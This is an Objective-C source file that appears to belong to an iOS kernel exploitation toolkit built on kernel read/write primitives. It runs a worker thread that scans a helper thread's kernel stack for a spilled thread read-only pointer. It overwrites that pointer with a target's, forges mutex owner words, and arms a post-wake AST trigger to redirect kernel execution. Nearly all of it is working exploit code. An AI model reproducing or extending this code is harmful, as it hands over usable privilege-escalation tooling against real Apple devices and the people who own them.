#import "duo_worker_io.h"
#import "demo_target.h"
#import "krw_private.h"

#import <limits.h>
#import <mach/arm/thread_status.h>
#import <mach/exception_types.h>
#import <pthread.h>
#import <stdatomic.h>
#import <stddef.h>
#import <string.h>
#import <unistd.h>

static NSString* const RCDuoWorkerIOErrorDomain = @"com.0xjohnny.krw.duo-worker-io";


typedef NS_ENUM(uint32_t, RCIOPhase) {
    RCIOPhaseIdle,
    RCIOPhaseOwnerReady,
    RCIOPhaseInitialReady,
    RCIOPhaseTriggerReady,
    RCIOPhaseRestoreReady,
};

typedef NS_ENUM(uint32_t, RCIOCommand) {
    RCIOCommandNone,
    RCIOCommandStart,
    RCIOCommandTrigger,
    RCIOCommandRestore,
};

// The controller owns this session; its autonomous thread owns plan execution.
// Atomic phase and command values synchronize them. Timeouts use milliseconds.
typedef struct {
    pthread_t thread;
    BOOL threadCreated;
    _Atomic BOOL workerDone;
    _Atomic RCIOPhase phase;
    _Atomic RCIOCommand command;
    int status;
    RCDuoTROPlan plan;
    RCDuoTROResult result;
} RCIOState;

static void* RCIOWorkerTROScript(void* rawState);

static NSError* RCIOError(NSInteger code, NSString* message) {
    return [NSError errorWithDomain:RCDuoWorkerIOErrorDomain code:code userInfo:@{NSLocalizedDescriptionKey : message}];
}

static BOOL RCIOWaitForPhase(RCIOState* state, RCIOPhase phase, uint32_t timeoutMs) {
    for (uint32_t elapsed = 0; elapsed < timeoutMs; elapsed += 10) {
        if (atomic_load_explicit(&state->phase, memory_order_acquire) >= phase || atomic_load_explicit(&state->workerDone, memory_order_acquire)) break;
        usleep(10000);
    }
    return atomic_load_explicit(&state->phase, memory_order_acquire) >= phase;
}

static RCIOCommand RCIOWaitForCommand(RCIOState* state, uint32_t timeoutMs) {
    for (uint32_t elapsed = 0; elapsed < timeoutMs; elapsed += 10) {
        if (atomic_load_explicit(&state->command, memory_order_acquire) != RCIOCommandNone || atomic_load_explicit(&state->workerDone, memory_order_acquire)) break;
        usleep(10000);
    }
    return atomic_exchange_explicit(&state->command, RCIOCommandNone, memory_order_acq_rel);
}

static BOOL RCIOSendCommand(RCIOState* state, RCIOPhase phase, RCIOCommand command) {
    if (atomic_load_explicit(&state->phase, memory_order_acquire) != phase || atomic_load_explicit(&state->workerDone, memory_order_acquire)) return NO;
    RCIOCommand expected = RCIOCommandNone;
    return atomic_compare_exchange_strong_explicit(&state->command, &expected, command, memory_order_release, memory_order_relaxed);
}

static void RCIOPublish(RCIOState* state, RCIOPhase phase, int status, const RCDuoTROResult* result) {
    state->status = status;
    if (result) state->result = *result;
    atomic_store_explicit(&state->phase, phase, memory_order_release);
}

static void RCIOMarkDone(RCIOState* state) {
    atomic_store_explicit(&state->workerDone, YES, memory_order_release);
}

static void RCIOSnapshot(RCIOState* state, int* status, RCDuoTROResult* result, BOOL* done) {
    atomic_thread_fence(memory_order_acquire);
    if (status) *status = state->status;
    if (result) *result = state->result;
    if (done) *done = atomic_load_explicit(&state->workerDone, memory_order_acquire);
}

static BOOL RCIOStatus(int status, NSError** error, NSString* operation) {
    if (status == KRWStatusOK) return YES;
    if (error) *error = RCIOError(status, [NSString stringWithFormat:@"%@ failed: %@", operation, krw_last_error().length ? krw_last_error() : @"unknown error"]);
    return NO;
}

BOOL RCDuoWorkerIOConnect(RCDuoWorkerIO* io, NSError** error) {
    if (!io || io->state || !RCDemoCurrentLayout() || !krw_info().kernelBase) {
        if (error) *error = RCIOError(4, @"RemoteCall KRW layout is not ready");
        return NO;
    }
    RCIOState* state = calloc(1, sizeof(*state));
    if (!state) {
        free(state);
        if (error) *error = RCIOError(5, @"worker state allocation failed");
        return NO;
    }
    state->status = KRWStatusInvalidArgument;
    io->state = state;
    return YES;
}

BOOL RCDuoWorkerIOTROBegin(RCDuoWorkerIO* io, const RCDuoTROPlan* plan, NSError** error) {
    RCIOState* state = io ? io->state : NULL;
    // A null-port rotation needs a second script. Join the prior script only
    // after its command flags prove that no trigger or restore remains.
    if (state && state->threadCreated && !io->pendingScript && !io->postWakeScript) {
        pthread_join(state->thread, NULL);
        memset(state, 0, sizeof(*state));
        state->status = KRWStatusInvalidArgument;
    }
    if (!state || io->pendingScript || io->postWakeScript || !plan || state->threadCreated) {
        if (error) *error = RCIOError(10, @"invalid TRO worker start");
        return NO;
    }
    state->plan = *plan;
    io->pendingScript = 1;
    int create = pthread_create(&state->thread, NULL, RCIOWorkerTROScript, state);
    if (create != 0) {
        io->pendingScript = 0;
        if (error) *error = RCIOError(10, [NSString stringWithFormat:@"TRO worker thread creation failed: %d", create]);
        return NO;
    }
    state->threadCreated = YES;
    if (!RCIOWaitForPhase(state, RCIOPhaseOwnerReady, 180000)) {
        if (error) *error = RCIOError(12, @"TRO worker did not publish the owner store");
        return NO;
    }
    int status = KRWStatusInvalidArgument;
    RCIOSnapshot(state, &status, NULL, NULL);
    if (status != KRWStatusOK) io->pendingScript = 0;
    return RCIOStatus(status, error, @"TRO owner store");
}

BOOL RCDuoWorkerIOTROFinish(RCDuoWorkerIO* io, RCDuoTROResult* result, NSError** error) {
    RCIOState* state = io ? io->state : NULL;
    if (!state || !io->pendingScript || !result || !RCIOSendCommand(state, RCIOPhaseOwnerReady, RCIOCommandStart) || !RCIOWaitForPhase(state, RCIOPhaseInitialReady, 180000)) {
        if (error) *error = RCIOError(13, @"TRO worker did not complete the stack handoff");
        return NO;
    }
    int status = KRWStatusPrimitiveFailed;
    RCIOSnapshot(state, &status, result, NULL);
    io->pendingScript = 0;
    io->postWakeScript = (result->flags & RCDuoTROResultPostWakeArmed) != 0;
    if (status != KRWStatusOK && error) {
        *error = RCIOError(14, [NSString stringWithFormat:@"TRO worker failed at phase %u", result->phase]);
    }
    return status == KRWStatusOK;
}

BOOL RCDuoWorkerIOTROTrigger(RCDuoWorkerIO* io, NSError** error) {
    RCIOState* state = io ? io->state : NULL;
    if (!state || !io->postWakeScript || io->postWakeTriggered || !RCIOSendCommand(state, RCIOPhaseInitialReady, RCIOCommandTrigger) || !RCIOWaitForPhase(state, RCIOPhaseTriggerReady, 180000)) {
        if (error) *error = RCIOError(18, @"post-wake trigger did not complete");
        return NO;
    }
    int status = KRWStatusPrimitiveFailed;
    RCDuoTROResult result = {0};
    RCIOSnapshot(state, &status, &result, NULL);
    BOOL passed = status == KRWStatusOK && result.phase == 8 && (result.flags & (RCDuoTROResultTriggered | RCDuoTROResultQuiesced)) == (RCDuoTROResultTriggered | RCDuoTROResultQuiesced);
    // Restore starts from TriggerReady even if the trigger write failed.
    io->postWakeTriggered = 1;
    if (!passed && error) {
        *error = RCIOError(19, @"post-wake trigger failed");
    }
    return passed;
}

BOOL RCDuoWorkerIOTRORestore(RCDuoWorkerIO* io, NSError** error) {
    RCIOState* state = io ? io->state : NULL;
    if (!state || !io->postWakeScript || !RCIOSendCommand(state, io->postWakeTriggered ? RCIOPhaseTriggerReady : RCIOPhaseInitialReady, RCIOCommandRestore) ||
        !RCIOWaitForPhase(state, RCIOPhaseRestoreReady, 180000)) {
        if (error) *error = RCIOError(18, @"post-wake restore did not complete");
        return NO;
    }
    int status = KRWStatusPrimitiveFailed;
    RCDuoTROResult result = {0};
    RCIOSnapshot(state, &status, &result, NULL);
    BOOL passed = status == KRWStatusOK && result.phase == 9 && (result.flags & (RCDuoTROResultRestored | RCDuoTROResultQuiesced)) == (RCDuoTROResultRestored | RCDuoTROResultQuiesced);
    if (passed) {
        io->postWakeScript = 0;
        io->postWakeTriggered = 0;
    } else if (error) {
        *error = RCIOError(19, @"post-wake restore failed");
    }
    return passed;
}

void RCDuoWorkerIOClose(RCDuoWorkerIO* io) {
    RCIOState* state = io ? io->state : NULL;
    if (!state) return;
    BOOL done = NO;
    RCIOSnapshot(state, NULL, NULL, &done);
    if (state->threadCreated && !done && (io->pendingScript || io->postWakeScript)) {
        fprintf(stderr, "RC DUO WORKER_IO retained=1 reason=active-worker\n");
        return;
    }
    if (state->threadCreated) pthread_join(state->thread, NULL);
    free(state);
    memset(io, 0, sizeof(*io));
}

static BOOL RCIOWorkerRead64(uint64_t address, uint64_t* value) {
    return krw_kreadbuf(address, value, sizeof(*value)) == KRWStatusOK;
}

static BOOL RCIOWorkerFindTROStackSignature(uint64_t savedState, uint64_t kernelSP, uint64_t dummyTro, uint64_t masks, uint64_t* troSlot, uint64_t* maskSlot) {
    const RCDemoLayout* o = RCDemoCurrentLayout();
    if (RCArmKernelSavedStateSPOffset < 0x10) return NO;
    uint64_t rawFP = 0;
    if (!RCIOWorkerRead64(savedState + RCArmKernelSavedStateSPOffset - 0x10, &rawFP)) return NO;
    uint64_t fp = RCDemoPointerForAccess(rawFP);
    uint64_t spill = 0;
    for (unsigned frame = 0; frame < 16; ++frame) {
        if (!RCDemoKernelPointer(fp) || fp <= kernelSP || fp - kernelSP > 0x4000) break;
        uint64_t value = 0;
        uint64_t candidate = fp + (int32_t)o->tro_spill_from_fp;
        if (!RCIOWorkerRead64(candidate, &value)) return NO;
        if (RCDemoPointerForAccess(value) == dummyTro) spill = candidate;
        if (spill) break;
        uint64_t previous = 0;
        if (!RCIOWorkerRead64(fp, &previous)) return NO;
        uint64_t next = RCDemoPointerForAccess(previous);
        if (next <= fp) break;
        fp = next;
    }
    if (!spill) {
        // Search only the helper's 16 KiB stack, using the profiled return and spill.
        uint64_t end = (savedState & ~UINT64_C(0x3fff)) + 0x4000;
        size_t size = end > kernelSP ? (size_t)(end - kernelSP) : 0;
        uint8_t* bytes = size >= 0x80 && size <= 0x4000 ? malloc(size) : NULL;
        if (!bytes || krw_kreadbuf(kernelSP, bytes, size) != KRWStatusOK) {
            free(bytes);
            return NO;
        }
        for (size_t offset = 8; offset + 8 <= size; offset += 8) {
            uint64_t value = 0;
            memcpy(&value, bytes + offset, sizeof(value));
            if (RCDemoPointerForAccess(value) != o->tro_lock_return) continue;
            uint64_t candidate = kernelSP + offset - 8 + (int32_t)o->tro_spill_from_fp;
            if (candidate < kernelSP || candidate + 8 > end) continue;
            memcpy(&value, bytes + candidate - kernelSP, sizeof(value));
            if (RCDemoPointerForAccess(value) == dummyTro) {
                if (spill) {
                    spill = 0;
                    break;
                }
                spill = candidate;
            }
        }
        free(bytes);
    }
    if (!spill) return NO;
    unsigned matches = 0;
    for (int32_t delta = -0x20; delta <= 0x20; delta += 8) {
        uint64_t candidate = 0;
        if (delta && !RCIOWorkerRead64(spill + delta, &candidate)) return NO;
        if (delta && candidate == masks) {
            *maskSlot = spill + delta;
            ++matches;
        }
    }
    *troSlot = spill;
    return matches == 1;
}

static int RCIOWorkerRestorePostWake(const RCDuoTROPostWakePlan* postWake) {
    int finalStatus = KRWStatusOK;
    for (unsigned i = 0; i < 2; ++i) {
        int status = krw_kwrite64(postWake->restoreAddress[i], postWake->restoreValue[i]);
        if (status != KRWStatusOK && finalStatus == KRWStatusOK) finalStatus = status;
    }
    int quiesceStatus = krw_transport_quiesce(180000);
    if (quiesceStatus != KRWStatusOK && finalStatus == KRWStatusOK) finalStatus = quiesceStatus;
    return finalStatus;
}

static int RCIOWorkerCompleteWord(uint64_t address, uint64_t value) {
    return krw_kwrite64(address, value);
}

static void* RCIOWorkerTROScript(void* rawState) {
    RCIOState* state = rawState;
    RCDuoTROPlan plan = state->plan;
    const RCDemoLayout* o = RCDemoCurrentLayout();
    BOOL hasPostWake = plan.postWake.triggerAddress != 0;
    BOOL postWakeValid = YES;
    if (hasPostWake) {
        postWakeValid = (plan.postWake.triggerAddress & 7) == 0 && RCDemoKernelPointer(plan.postWake.triggerAddress);
        for (unsigned i = 0; i < 2 && postWakeValid; ++i) {
            postWakeValid = plan.postWake.restoreAddress[i] != 0 && (plan.postWake.restoreAddress[i] & 7) == 0 && RCDemoKernelPointer(plan.postWake.restoreAddress[i]);
        }
    } else {
        postWakeValid = plan.postWake.triggerValue == 0;
        for (unsigned i = 0; i < 2 && postWakeValid; ++i) {
            postWakeValid = plan.postWake.restoreAddress[i] == 0 && plan.postWake.restoreValue[i] == 0;
        }
    }
    BOOL valid = plan.ownerCtid > 0 && plan.ownerCtid < UINT32_C(0x40000000) && RCDemoKernelPointer(plan.helperThread) && RCDemoKernelPointer(plan.dummyThread) &&
                 RCDemoKernelPointer(plan.dummyTro) && RCDemoKernelPointer(plan.targetTro) && plan.dummyTro != plan.targetTro && plan.dummyMutex == plan.dummyThread + o->thread_mutex_lck_mtx_data &&
                 (plan.dummyMutex & 7) == 0 && plan.masks != 0 && postWakeValid;
    if (!valid) {
        fprintf(stderr, "RC DUO WORKER_IO script_plan=INVALID\n");
        RCIOPublish(state, RCIOPhaseOwnerReady, KRWStatusInvalidArgument, NULL);
        RCIOMarkDone(state);
        return NULL;
    }
    int status = RCIOWorkerCompleteWord(plan.dummyMutex, plan.ownerCtid);
    RCIOPublish(state, RCIOPhaseOwnerReady, status, NULL);
    if (status != KRWStatusOK) {
        RCIOMarkDone(state);
        return NULL;
    }
    RCDuoTROResult result = {.phase = 1};
    // Wait for Start so the resumed helper has published its kernel stack.
    if (RCIOWaitForCommand(state, 30000) != RCIOCommandStart) {
        fprintf(stderr, "RC DUO WORKER_IO script_start=TIMEOUT\n");
        int restoreStatus = krw_kwrite64(plan.dummyMutex, 0);
        int drainStatus = krw_transport_quiesce(180000);
        (void)restoreStatus;
        if (drainStatus == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
        RCIOPublish(state, RCIOPhaseInitialReady, KRWStatusPrimitiveFailed, &result);
        RCIOMarkDone(state);
        return NULL;
    }
    // All dependent kernel I/O originates on this worker.
    usleep(100000);
    uint64_t raw = 0, kstack = 0, savedSP = 0, kernelSP = 0, troSlot = 0, savedTro = 0, savedMask = 0;
    uint64_t maskSlot = 0, mutexWord = 0, mutexReadback = 0;
    BOOL success = NO;
    uint32_t failurePhase = 0;
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        result.phase = 2;
        if (RCIOWorkerRead64(plan.helperThread + RCThreadKernelStackOffset, &raw)) {
            kstack = RCDemoPointerForAccess(raw);
            if (RCDemoKernelPointer(kstack) && RCIOWorkerRead64(kstack + RCArmKernelSavedStateSPOffset, &savedSP)) {
                kernelSP = RCDemoPointerForAccess(savedSP);
                if (RCDemoKernelPointer(kernelSP)) break;
            }
        }
        usleep(50000);
    }
    if (!RCDemoKernelPointer(kernelSP)) goto release_mutex;
    result.phase = 3;
    if (!RCIOWorkerFindTROStackSignature(kstack, kernelSP, plan.dummyTro, plan.masks, &troSlot, &maskSlot) || !RCIOWorkerRead64(troSlot, &savedTro) ||
        !RCIOWorkerRead64(maskSlot, &savedMask) || RCDemoPointerForAccess(savedTro) != plan.dummyTro || savedMask != plan.masks) {
        goto release_mutex;
    }
    result.phase = 4;
    result.flags |= RCDuoTROResultRetargetAttempted;
    status = krw_kwrite64(troSlot, plan.targetTro);
    if (status != KRWStatusOK) goto release_mutex;
    result.flags |= RCDuoTROResultRetargeted;
    /* The exact carrier already waits its hardware completion window.
     * Starting a new bulk-read model solely to verify this blocked stack slot
     * has wedged after a successful store. The
     * helper cannot consume X27 while its mutex still has our live owner; move
     * directly to Cyanide's ownerless handoff.  If either exact store were not
     * to land, the later helper/guard proof fails closed without dispatching a
     * target PC. */
    result.phase = 6;
    status = krw_kwrite64(plan.dummyMutex, UINT64_C(0x0000000040000000));
    if (status != KRWStatusOK) goto complete;
    result.flags |= RCDuoTROResultOwnerless;
    result.phase = 7;
    status = krw_transport_quiesce(180000);
    if (status == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    success = (result.flags & (RCDuoTROResultRetargeted | RCDuoTROResultOwnerless | RCDuoTROResultQuiesced)) == (RCDuoTROResultRetargeted | RCDuoTROResultOwnerless | RCDuoTROResultQuiesced);
    goto complete;
    /* Recovery path for a failed stack signature or retarget store. */
release_mutex:
    // On failure, release only a complete parked mutex state.
    if (!(result.flags & RCDuoTROResultRetargeted)) failurePhase = result.phase;
    result.phase = 5;
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        if (RCIOWorkerRead64(plan.dummyMutex, &mutexWord)) {
            uint32_t state = (uint32_t)mutexWord;
            uint32_t owner = state & UINT32_C(0x0fffffff);
            uint32_t flags = state & UINT32_C(0xf0000000);
            uint32_t tails = (uint32_t)(mutexWord >> 32);
            if (owner == plan.ownerCtid && flags == UINT32_C(0x40000000) && tails == 0) break;
        }
        usleep(20000);
    }
    if (((uint32_t)mutexWord & UINT32_C(0x0fffffff)) != plan.ownerCtid || ((uint32_t)mutexWord & UINT32_C(0xf0000000)) != UINT32_C(0x40000000) || (mutexWord >> 32) != 0) goto complete;
    result.phase = 6;
    status = krw_kwrite64(plan.dummyMutex, UINT64_C(0x0000000040000000));
    if (status != KRWStatusOK) goto complete;
    // The read may see the ownerless word or the zero consumed by its waiter.
    if (!RCIOWorkerRead64(plan.dummyMutex, &mutexReadback) || (mutexReadback != UINT64_C(0x0000000040000000) && mutexReadback != 0)) goto complete;
    result.flags |= RCDuoTROResultOwnerless;
    result.phase = 7;
    status = krw_transport_quiesce(180000);
    if (status == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    success = (result.flags & (RCDuoTROResultRetargeted | RCDuoTROResultOwnerless | RCDuoTROResultQuiesced)) == (RCDuoTROResultRetargeted | RCDuoTROResultOwnerless | RCDuoTROResultQuiesced);
complete:;
    if (!success && failurePhase) result.phase = failurePhase;
    int finalStatus = success ? KRWStatusOK : KRWStatusPrimitiveFailed;
    if (success && hasPostWake) result.flags |= RCDuoTROResultPostWakeArmed;
    RCIOPublish(state, RCIOPhaseInitialReady, finalStatus, &result);
    if (!success || !hasPostWake) {
        RCIOMarkDone(state);
        return NULL;
    }
    /* The target action is installed only after the controller wakes the
     * parked helper. Trigger sets the prevalidated AST word. A direct Restore
     * command skips that write and performs the same failure cleanup. */
    RCIOCommand command = RCIOWaitForCommand(state, 120000);
    if (command != RCIOCommandTrigger) {
        result.phase = 9;
        result.flags &= ~RCDuoTROResultQuiesced;
        finalStatus = RCIOWorkerRestorePostWake(&plan.postWake);
        if (finalStatus == KRWStatusOK) {
            result.flags |= RCDuoTROResultRestored | RCDuoTROResultQuiesced;
        }
        RCIOPublish(state, RCIOPhaseRestoreReady, command == RCIOCommandRestore ? finalStatus : KRWStatusPrimitiveFailed, &result);
        RCIOMarkDone(state);
        return NULL;
    }
    result.phase = 8;
    result.flags &= ~RCDuoTROResultQuiesced;
    finalStatus = krw_kwrite64_exact_noreadback(plan.postWake.triggerAddress, plan.postWake.triggerValue);
    if (finalStatus == KRWStatusOK) {
        result.flags |= RCDuoTROResultTriggered;
        finalStatus = krw_transport_quiesce(180000);
        if (finalStatus == KRWStatusOK) result.flags |= RCDuoTROResultQuiesced;
    }
    RCIOPublish(state, RCIOPhaseTriggerReady, finalStatus, &result);
    command = RCIOWaitForCommand(state, 120000);
    result.phase = 9;
    result.flags &= ~RCDuoTROResultQuiesced;
    finalStatus = RCIOWorkerRestorePostWake(&plan.postWake);
    if (finalStatus == KRWStatusOK) {
        result.flags |= RCDuoTROResultRestored | RCDuoTROResultQuiesced;
    }
    RCIOPublish(state, RCIOPhaseRestoreReady, command == RCIOCommandRestore ? finalStatus : KRWStatusPrimitiveFailed, &result);
    RCIOMarkDone(state);
    return NULL;
}
